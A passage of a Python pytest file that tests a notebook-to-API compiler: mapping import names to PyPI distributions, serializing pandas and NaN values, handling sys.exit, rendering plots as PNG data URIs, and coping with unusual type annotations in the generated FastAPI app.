        "PIL": "pillow",
        "cv2": "opencv-python",
        "bs4": "beautifulsoup4",
        "yaml": "PyYAML",
        "skimage": "scikit-image",
        "dotenv": "python-dotenv",
        "IPython": "ipython",
    }
    for import_name, distribution in expected.items():
        assert compiler_module.distribution_name_for_import(import_name) == distribution
    # Names that match their distribution, or are unknown, are unchanged.
    assert compiler_module.distribution_name_for_import("numpy") == "numpy"
    assert compiler_module.distribution_name_for_import("totally_unknown_xyz") == "totally_unknown_xyz"


def test_distribution_name_for_import_maps_more_mismatched_import_names_when_not_installed(monkeypatch):
    """`import jose`, `import slugify`, `import grpc` or `import faiss` were
    written to requirements.txt as-is when the compiling host lacked them --
    names that are missing from PyPI or, for slugify, a different project."""
    from backend import compiler as compiler_module

    monkeypatch.setattr(compiler_module, "_installed_packages_distributions", lambda: {})

    expected = {
        "jose": "python-jose",
        "slugify": "python-slugify",
        "github": "PyGithub",
        "googleapiclient": "google-api-python-client",
        "grpc": "grpcio",
        "pywt": "PyWavelets",
        "faiss": "faiss-cpu",
        "socks": "PySocks",
        "ruamel": "ruamel.yaml",
        "imblearn": "imbalanced-learn",
        "sksurv": "scikit-survival",
        "skvideo": "scikit-video",
        "cairo": "pycairo",
        "pkg_resources": "setuptools",
        "telegram": "python-telegram-bot",
        "dns": "dnspython",
        "speech_recognition": "SpeechRecognition",
        "ldap": "python-ldap",
    }
    for import_name, distribution in expected.items():
        assert compiler_module.distribution_name_for_import(import_name) == distribution


def test_distribution_name_for_import_prefers_what_is_actually_installed(monkeypatch):
    from backend import compiler as compiler_module

    # The installed metadata is authoritative over the static alias table.
    monkeypatch.setattr(
        compiler_module, "_installed_packages_distributions",
        lambda: {"sklearn": ["scikit-learn-intelex"]},
    )
    assert compiler_module.distribution_name_for_import("sklearn") == "scikit-learn-intelex"


def test_resolve_requirements_writes_real_distribution_names_for_uninstalled_aliases(monkeypatch):
    from backend import compiler as compiler_module

    monkeypatch.setattr(compiler_module, "_installed_packages_distributions", lambda: {})

    lines = compiler_module.resolve_requirements({"sklearn", "PIL", "pandas"})
    names = {line.split("==")[0].split(">=")[0] for line in lines}

    assert {"scikit-learn", "pillow"} <= names
    assert "sklearn" not in names and "PIL" not in names


def test_field_name_prefixes_only_leading_underscore_parameters():
    from backend.generator.api_generator import _field_name

    assert _field_name({"name": "x"}) == "x"
    assert _field_name({"name": "x_"}) == "x_"
    assert _field_name({"name": "_x"}) == "p_x"
    assert _field_name({"name": "__x"}) == "p__x"


def test_compiler_pipeline_leading_underscore_parameters_no_longer_crash_the_app(tmp_path):
    """Confirmed before this: a parameter like `_df` or `__x` made Pydantic
    raise "Fields must not use names with leading underscores" when the
    compiled app was imported -- compile succeeded, then *every* endpoint in
    the notebook was dead."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "def mix(_x: int = 1, __y: int = 2, z: int = 3) -> int:\n"
                    "    return _x * 100 + __y * 10 + z\n\n"
                    "def only_kw(a: int, *, _flag: bool = False) -> int:\n"
                    "    return a + (100 if _flag else 0)\n\n"
                    "def required(_data: list[int]) -> int:\n    return sum(_data)\n\n"
                    "# notebook-to-api: background\n"
                    "def train(_n: int) -> int:\n    return _n * 2\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys
import time

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def post(path, body):
    return client.post(path, json=body, headers=headers)

# The JSON keys are the parameters' real names.
assert post("/mix", {{"_x": 5, "__y": 6, "z": 7}}).json() == {{"result": 567}}
assert post("/mix", {{}}).json() == {{"result": 123}}
assert post("/only_kw", {{"a": 1, "_flag": True}}).json() == {{"result": 101}}
assert post("/required", {{"_data": [1, 2, 3]}}).json() == {{"result": 6}}
assert post("/required", {{}}).status_code == 422

task_id = post("/train", {{"_n": 4}}).json()["task_id"]
deadline = time.time() + 10
while True:
    task = client.get("/tasks/" + task_id, headers=headers).json()
    if task["status"] != "processing":
        break
    assert time.time() < deadline, "task never finished"
    time.sleep(0.02)
assert task["status"] == "completed" and task["result"] == 8, task

# ... and the published schema uses them too, not the internal attribute names.
schema = client.get("/openapi.json").json()["components"]["schemas"]
assert list(schema["MixRequest"]["properties"]) == ["_x", "__y", "z"], schema["MixRequest"]
print("UNDERSCORE_PARAMS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "UNDERSCORE_PARAMS_E2E_OK" in proc.stdout


def test_compiler_pipeline_range_pandas_missing_values_and_nan_fields_are_plain_json(tmp_path):
    """Confirmed before this: `return range(n)` was a 500, pd.NaT came back
    as the string "NaT", pd.NA as a junk {"__module__": "pandas"} object, and
    a Decimal('NaN') or a dataclass holding a float NaN crashed response
    serialization."""
    pytest.importorskip("pandas")

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "import dataclasses, decimal\n"
                    "import pandas as pd\n"
                    "@dataclasses.dataclass\n"
                    "class Stats:\n    mean: float\n    n: int\n\n"
                    "def counted(n: int):\n    return range(n)\n\n"
                    "def missing(n: int):\n    return {'when': pd.NaT, 'v': pd.NA, 'ok': 1}\n\n"
                    "def stats(n: int):\n    return Stats(float('nan'), n)\n\n"
                    "def decimals(n: int):\n"
                    "    return {'nan': decimal.Decimal('NaN'), 'inf': decimal.Decimal('Infinity'), "
                    "'ok': decimal.Decimal('2.5')}\n\n"
                    "def frame(n: int):\n"
                    "    return pd.DataFrame({'t': [pd.NaT, pd.Timestamp('2024-01-02')], "
                    "'v': pd.array([1, None], dtype='Int64')})\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def call(name):
    response = client.post("/" + name, json={{"n": 3}}, headers=headers)
    assert response.status_code == 200, (name, response.status_code, response.text)
    return response.json()["result"]

assert call("counted") == [0, 1, 2]
assert call("missing") == {{"when": None, "v": None, "ok": 1}}
assert call("stats") == {{"mean": None, "n": 3}}
assert call("decimals") == {{"nan": None, "inf": None, "ok": 2.5}}
assert call("frame") == [{{"t": None, "v": 1}}, {{"t": "2024-01-02T00:00:00", "v": None}}]
print("JSON_SAFE_EXTRAS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "JSON_SAFE_EXTRAS_E2E_OK" in proc.stdout


def test_find_import_time_hazards_reports_only_import_time_failures():
    from backend.compiler import _find_import_time_hazards

    cells = [
        'import pandas as pd\ndf = pd.read_csv("data.csv")\nname = input("who?")\n',
        # Run on demand, never on import -> not hazards.
        'def load():\n    return pd.read_csv("inside.csv")\nclass A:\n    x = open("c.txt")\n'
        'f = lambda: pd.read_csv("lam.csv")\n',
        # A main-guard body never runs on import; its else branch does.
        'if __name__ == "__main__":\n    pd.read_csv("main.csv")\nelse:\n    open("else.txt")\n',
        'import numpy as np\nm = np.load("w.npy")\nwith open("r.json") as fh:\n    d = fh.read()\n'
        'open("out.txt", "w")\npd.read_csv("/abs.csv")\npd.read_csv("http://x/y.csv")\n'
        'for i in range(2):\n    pd.read_excel("loop.xlsx")\n'
        'try:\n    pd.read_parquet(path="p.parquet")\nexcept Exception:\n    pass\n',
        "def broken(:\n",
    ]

    found = [
        (h["cell"], h["line"], h["kind"], h["call"], h["path"])
        for h in _find_import_time_hazards(cells) if h["kind"] != "request_read"
    ]

    assert found == [
        (1, 2, "file_read", "pd.read_csv", "data.csv"),
        (1, 3, "input", "input", None),
        (3, 4, "file_read", "open", "else.txt"),
        (4, 2, "file_read", "np.load", "w.npy"),
        (4, 3, "file_read", "open", "r.json"),
        (4, 9, "file_read", "pd.read_excel", "loop.xlsx"),
        (4, 11, "file_read", "pd.read_parquet", "p.parquet"),
    ]
    assert _find_import_time_hazards([]) == []


def test_compiler_pipeline_sys_exit_and_keyboard_interrupt_fail_the_call_instead_of_hanging(tmp_path):
    """Confirmed before this: a notebook function calling sys.exit()/exit() or
    raising SystemExit/KeyboardInterrupt raised a BaseException that no
    `except Exception` caught, and the request (or background task) hung
    instead of ever answering."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "import sys\n"
                    "def quits(n: int):\n    sys.exit(3)\n\n"
                    "def bare_exit(n: int):\n    exit()\n\n"
                    "def interrupted(n: int):\n    raise KeyboardInterrupt()\n\n"
                    "async def async_quits(n: int):\n    raise SystemExit('bye')\n\n"
                    "def fine(n: int) -> int:\n    return n + 1\n\n"
                    "# notebook-to-api: background\n"
                    "def train(n: int):\n    sys.exit(1)\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys
import time

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

expected = {{
    "quits": "sys.exit(3)",
    "bare_exit": "sys.exit(None)",
    "interrupted": "KeyboardInterrupt",
    "async_quits": "sys.exit('bye')",
}}
for name, fragment in expected.items():
    response = client.post("/" + name, json={{"n": 1}}, headers=headers)
    assert response.status_code == 500, (name, response.status_code, response.text)
    assert fragment in response.json()["detail"], (name, response.text)

# The app is still alive and answering afterwards.
assert client.post("/fine", json={{"n": 1}}, headers=headers).json() == {{"result": 2}}

task_id = client.post("/train", json={{"n": 1}}, headers=headers).json()["task_id"]
deadline = time.time() + 10
while True:
    task = client.get("/tasks/" + task_id, headers=headers).json()
    if task["status"] != "processing":
        break
    assert time.time() < deadline, "task never left processing"
    time.sleep(0.02)
assert task["status"] == "failed" and "sys.exit(1)" in task["error"], task

print("EXIT_SHIELD_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "EXIT_SHIELD_E2E_OK" in proc.stdout


def test_compiler_pipeline_matplotlib_figures_axes_and_pil_images_come_back_as_png_data_uris(tmp_path):
    """Confirmed before this: returning a matplotlib Figure/Axes or a PIL
    image -- what a plotting notebook function naturally returns -- was a
    500 "not JSON-serializable"."""
    pytest.importorskip("matplotlib")
    pytest.importorskip("PIL")
    pytest.importorskip("pandas")

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "import matplotlib\nmatplotlib.use('Agg')\n"
                    "import matplotlib.pyplot as plt\n"
                    "import pandas as pd\n"
                    "from PIL import Image\n"
                    "def chart(n: int):\n"
                    "    fig, ax = plt.subplots()\n    ax.plot(range(n))\n    return fig\n\n"
                    "def frame_plot(n: int):\n"
                    "    return pd.DataFrame({'a': list(range(n))}).plot()\n\n"
                    "def picture(n: int):\n    return Image.new('RGB', (4, 4), 'red')\n\n"
                    "def nested(n: int):\n    return {'img': Image.new('RGB', (2, 2)), 'n': n}\n\n"
                    "def open_figures(n: int) -> int:\n    return len(plt.get_fignums())\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import base64
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}
PREFIX = "data:image/png;base64,"

def call(name):
    response = client.post("/" + name, json={{"n": 3}}, headers=headers)
    assert response.status_code == 200, (name, response.status_code, response.text)
    return response.json()["result"]

def assert_png(uri):
    assert uri.startswith(PREFIX), uri[:40]
    assert base64.b64decode(uri[len(PREFIX):]).startswith(b"\\x89PNG")

assert_png(call("chart"))
assert_png(call("frame_plot"))
assert_png(call("picture"))
nested = call("nested")
assert_png(nested["img"]) and nested["n"] == 3

# Figures are closed after rendering, so a busy server doesn't leak one per call.
for _ in range(3):
    call("chart")
assert call("open_figures") == 0

print("PNG_RESULTS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=90,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "PNG_RESULTS_E2E_OK" in proc.stdout


def test_arg_annotation_source_infers_unannotated_types_from_the_default():
    from backend.generator.api_generator import _arg_annotation_source

    def arg(**fields):
        return {"name": "x", **fields}

    # An explicit annotation always wins.
    assert _arg_annotation_source(arg(type="List[int]", has_default=True, default=5))[0] == "List[int]"
    # Otherwise the default's literal type decides...
    for default, expected in ((True, "bool"), (1.5, "float"), ("s", "str"), ([1], "list"), ({"a": 1}, "dict")):
        assert _arg_annotation_source(arg(has_default=True, default=default)) == (expected, set())
    # ... except a whole-number default, which also takes fractions (`rate=0`).
    assert _arg_annotation_source(arg(has_default=True, default=3)) == ("Union[int, float]", {"Union"})
    # ... and with nothing to go on, any JSON value is accepted.
    assert _arg_annotation_source(arg()) == ("Any", {"Any"})
    assert _arg_annotation_source(arg(has_default=True, default=None)) == ("Any", {"Any"})
    assert _arg_annotation_source(arg(has_default=True, default="X.Y", default_is_literal=False)) == ("Any", {"Any"})


def test_compiler_pipeline_unannotated_parameters_accept_json_numbers(tmp_path):
    """Confirmed before this: every unannotated parameter was forced to
    `str`, so the most ordinary notebook function -- `def add(a, b)` --
    answered `add(1, 2)` with a 422 "Input should be a valid string"."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "def add(a, b):\n    return a + b\n\n"
                    "def scale(x, factor=2, label='n', verbose=False, extras=None):\n"
                    "    return [x * factor, label, verbose, extras]\n\n"
                    "def typed(x: str, n=3) -> str:\n    return x * n\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def post(path, body):
    return client.post(path, json=body, headers=headers)

# No annotation and no default: any JSON value.
assert post("/add", {{"a": 1, "b": 2}}).json() == {{"result": 3}}
assert post("/add", {{"a": 1.5, "b": 2}}).json() == {{"result": 3.5}}
assert post("/add", {{"a": "x", "b": "y"}}).json() == {{"result": "xy"}}
assert post("/add", {{"a": 1}}).status_code == 422  # still required

# No annotation: the type follows the default.
assert post("/scale", {{"x": 4}}).json() == {{"result": [8, "n", False, None]}}
assert post("/scale", {{"x": 4, "factor": 3, "verbose": True}}).json() == {{"result": [12, "n", True, None]}}
assert post("/scale", {{"x": 1, "factor": "three"}}).status_code == 422
assert post("/typed", {{"x": "ab"}}).json() == {{"result": "ababab"}}

properties = client.get("/openapi.json").json()["components"]["schemas"]["ScaleRequest"]["properties"]
assert [m["type"] for m in properties["factor"]["anyOf"]] == ["integer", "number"], properties
assert properties["factor"]["default"] == 2, properties
assert properties["verbose"]["type"] == "boolean", properties
print("UNANNOTATED_PARAMS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "UNANNOTATED_PARAMS_E2E_OK" in proc.stdout


def test_annotation_qualifier_leaves_lambda_and_comprehension_variables_alone():
    from backend.generator.api_generator import _resolve_annotation_source

    # Names bound by the lambda/comprehension are not notebook attributes.
    assert _resolve_annotation_source("lambda v: v + OFFSET")[0] == "lambda v: v + notebook_module.OFFSET"
    assert _resolve_annotation_source("[i * K for i in range(3)]")[0] == "[i * notebook_module.K for i in range(3)]"
    assert _resolve_annotation_source("{k: v for k, v in PAIRS}")[0] == "{k: v for k, v in notebook_module.PAIRS}"
    # Outside any inner scope a bare name is still the notebook's.
    assert _resolve_annotation_source("v")[0] == "notebook_module.v"


def test_json_safe_example_reduces_defaults_to_json_values():
    import math

    from backend.generator.api_generator import _json_safe_example

    assert _json_safe_example({"s": {3, 1, 2}, "t": (1, 2), "b": b"ab", "n": float("nan"), "i": math.inf, "ok": 1.5}) == {
        "s": [1, 2, 3], "t": [1, 2], "b": "ab", "n": None, "i": None, "ok": 1.5,
    }
    assert _json_safe_example({"mixed": {1, "a"}})["mixed"] in ([1, "a"], ["a", 1])


def test_compiler_pipeline_non_json_parameter_defaults_no_longer_break_openapi(tmp_path):
    """Confirmed before this: a default of np.nan / float('inf') / bytes / a
    set / a custom object made GET /openapi.json answer 500 (so /docs,
    export-openapi and every generated SDK broke) though calling the
    endpoint worked; and a lambda default had its own parameter rewritten to
    a nonexistent notebook attribute, failing every call."""
    pytest.importorskip("numpy")

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "import numpy as np\n"
                    "class Cfg:\n    pass\n"
                    "CFG = Cfg()\n"
                    "def nan_default(x: float = np.nan) -> str:\n    return str(x)\n\n"
                    "def inf_default(x: float = float('inf')) -> str:\n    return str(x)\n\n"
                    "def bytes_default(b: bytes = b'ab') -> int:\n    return len(b)\n\n"
                    "def set_default(s: set = {1, 2}) -> int:\n    return len(s)\n\n"
                    "def object_default(x: int, cfg=CFG) -> int:\n    return x\n\n"
                    "def lambda_default(x: int, cb=lambda v: v * 2) -> int:\n    return cb(x)\n\n"
                    "def comprehension_default(squares=[i * i for i in range(3)]) -> list:\n"
                    "    return squares\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def call(name, body):
    response = client.post("/" + name, json=body, headers=headers)
    assert response.status_code == 200, (name, response.status_code, response.text)
    return response.json()["result"]

# The schema serves, and /docs' own source with it.
response = client.get("/openapi.json")
assert response.status_code == 200, response.text
schemas = response.json()["components"]["schemas"]
assert "Nan_defaultRequest" in schemas

# The real defaults still reach the functions.
assert call("nan_default", {{}}) == "nan"
assert call("inf_default", {{}}) == "inf"
assert call("bytes_default", {{}}) == 2
assert call("set_default", {{}}) == 2
assert call("set_default", {{"s": [1, 2, 3]}}) == 3
assert call("object_default", {{"x": 5}}) == 5
assert call("lambda_default", {{"x": 4}}) == 8
assert call("comprehension_default", {{}}) == [0, 1, 4]

print("NON_JSON_DEFAULTS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "NON_JSON_DEFAULTS_E2E_OK" in proc.stdout


def test_endpoint_python_name_renames_only_builtin_named_handlers():
    from backend.generator.api_generator import _endpoint_python_name

    assert _endpoint_python_name("train_model") == "train_model"
    assert _endpoint_python_name("list") == "_endpoint_list"
    assert _endpoint_python_name("isinstance") == "_endpoint_isinstance"


def test_compiler_pipeline_functions_named_like_builtins_do_not_break_the_app(tmp_path):
    """Confirmed before this: a notebook function named list/int/set/range/
    type/isinstance/getattr was defined under that name at the generated
    app.py's module level, shadowing the builtin for the app's own code --
    every endpoint then answered 500 (not just that one) and /openapi.json
    too."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "def isinstance(x: int = 1) -> int:\n    return 11\n\n"
                    "def list(x: int = 1) -> int:\n    return 12\n\n"
                    "def int(x: str = '1') -> str:\n    return 'int:' + x\n\n"
                    "def type(x: float = 1.0) -> float:\n    return x * 2\n\n"
                    "# notebook-to-api: background\n"
                    "def range(n: float = 1.0) -> float:\n    return n + 1\n\n"
                    "def other(x: float = 1.0) -> float:\n    return x\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys
import time

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def post(path, body):
    return client.post(path, json=body, headers=headers)

assert post("/isinstance", {{}}).json() == {{"result": 11}}
assert post("/list", {{}}).json() == {{"result": 12}}
assert post("/int", {{"x": "5"}}).json() == {{"result": "int:5"}}
assert post("/type", {{"x": 2.5}}).json() == {{"result": 5.0}}
# Unrelated endpoints and the schema are unaffected.
assert post("/other", {{"x": 3.0}}).json() == {{"result": 3.0}}
assert client.get("/openapi.json").status_code == 200
paths = client.get("/openapi.json").json()["paths"]
assert {{"/isinstance", "/list", "/int", "/type", "/range", "/other"}} <= set(paths)

# A background endpoint with a builtin name works too.
task_id = post("/range", {{"n": 4.0}}).json()["task_id"]
deadline = time.time() + 10
while True:
    task = client.get("/tasks/" + task_id, headers=headers).json()
    if task["status"] != "processing":
        break
    assert time.time() < deadline, "task never finished"
    time.sleep(0.02)
assert task["status"] == "completed" and task["result"] == 5.0, task

print("BUILTIN_NAMES_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "BUILTIN_NAMES_E2E_OK" in proc.stdout


def test_annotation_qualifier_resolves_forward_references_but_not_literal_or_annotated_metadata():
    from backend.generator.api_generator import _resolve_annotation_source

    assert _resolve_annotation_source("'Later'")[0] == "notebook_module.Later"
    assert _resolve_annotation_source("List['Node']")[0] == "List[notebook_module.Node]"
    assert _resolve_annotation_source("Optional['int']")[0] == "Optional[int]"
    # Quoted values inside Literal, and Annotated's metadata, are not types.
    assert _resolve_annotation_source("Literal['a', 'Later']")[0] == "Literal['a', 'Later']"
    assert _resolve_annotation_source("Annotated[int, Field(description='must be Later')]")[0] == (
        "Annotated[int, Field(description='must be Later')]"
    )
    # Unparseable quoted text stays as it was.
    assert _resolve_annotation_source("'not a type!'")[0] == "'not a type!'"


def test_needs_safe_annotation_flags_only_risky_annotations():
    from backend.generator.api_generator import _needs_safe_annotation

    for risky in ("notebook_module.Item", "Iterator[int]", "re.Pattern", "np.float64",
                  "typing.TypedDict", "List[notebook_module.Node]", "Optional[Awaitable[int]]"):
        assert _needs_safe_annotation(risky), risky
    for plain in ("int", "str", "List[float]", "Optional[str]", "Dict[str, Any]", "datetime.date",
                  "pathlib.Path", "Literal['a', 'b']", "Any"):
        assert not _needs_safe_annotation(plain), plain


def test_compiler_pipeline_unmodelable_typing_annotations_and_forward_references_work(tmp_path):
    """Confirmed before this: Iterator[int] and typing.TypedDict crashed the
    whole generated app at import, re.Pattern broke /openapi.json, and a quoted
    forward reference to a class defined later (`x: 'Later'`) failed every call."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "import re, typing\n"
                    "from typing import Iterator, List, Literal, Annotated, Optional\n"
                    "from pydantic import BaseModel, Field\n"
                    "class Pt(typing.TypedDict):\n    x: int\n    y: int\n\n"
                    "def stream(it: Iterator[int]) -> int:\n    return 1\n\n"
                    "def matcher(p: re.Pattern) -> int:\n    return 2\n\n"
                    "def points(p: Pt) -> int:\n    return p['x'] + p['y']\n\n"
                    "def later(item: 'Later') -> int:\n    return 4\n\n"
                    "def nested(items: List['Later']) -> int:\n    return len(items)\n\n"
                    "class Later(BaseModel):\n    n: int = 0\n\n"
                    "def mode(m: Literal['a', 'b'] = 'a') -> str:\n    return m\n\n"
                    "def bounded(n: Annotated[int, Field(gt=0, description='positive')] = 1) -> int:\n"
                    "    return n\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def post(path, body):
    return client.post(path, json=body, headers=headers)

assert client.get("/openapi.json").status_code == 200
assert post("/stream", {{"it": [1, 2]}}).json() == {{"result": 1}}
assert post("/matcher", {{"p": "a+"}}).json() == {{"result": 2}}
assert post("/points", {{"p": {{"x": 1, "y": 2}}}}).json() == {{"result": 3}}
assert post("/later", {{"item": {{"n": 1}}}}).json() == {{"result": 4}}
assert post("/nested", {{"items": [{{}}, {{"n": 2}}]}}).json() == {{"result": 2}}

# Types Pydantic *can* model keep validating exactly as before.
assert post("/mode", {{"m": "b"}}).json() == {{"result": "b"}}
assert post("/mode", {{"m": "Later"}}).status_code == 422
assert post("/bounded", {{"n": 0}}).status_code == 422
print("ANNOTATION_ROBUSTNESS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "ANNOTATION_ROBUSTNESS_E2E_OK" in proc.stdout


def test_needs_safe_annotation_flags_builtin_classes_pydantic_cannot_model():
    from backend.generator.api_generator import _needs_safe_annotation

    for risky in ("range", "slice", "memoryview", "Optional[range]", "List[slice]",
                  "any", "callable", "Optional[callable]"):
        assert _needs_safe_annotation(risky), risky


def test_compiled_app_with_a_range_parameter_imports_and_serves(tmp_path):
    """Confirmed before this: `r: range` made the generated app raise
    PydanticSchemaGenerationError at import, taking every endpoint down."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()
    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4, "nbformat_minor": 5, "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "def span(r: range) -> int:\n    return len(r)\n\n"
                    "def ok(n: int) -> int:\n    return n\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

assert client.get("/openapi.json").status_code == 200
assert client.post("/ok", json={{"n": 3}}, headers=headers).json() == {{"result": 3}}
assert client.post("/span", json={{"r": [2, 7]}}, headers=headers).json() == {{"result": 5}}
print("RANGE_PARAM_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script], cwd=str(workdir),
        capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "RANGE_PARAM_E2E_OK" in proc.stdout


def test_compiled_app_with_builtin_function_annotations_imports_and_serves(tmp_path):
    """Confirmed before this: `a: any` / `cb: callable` (the builtin
    functions, a common slip for typing.Any / Callable) made the generated
    app raise PydanticSchemaGenerationError at import, taking every
    endpoint and /openapi.json down."""
    workdir = tmp_path / "workdir"
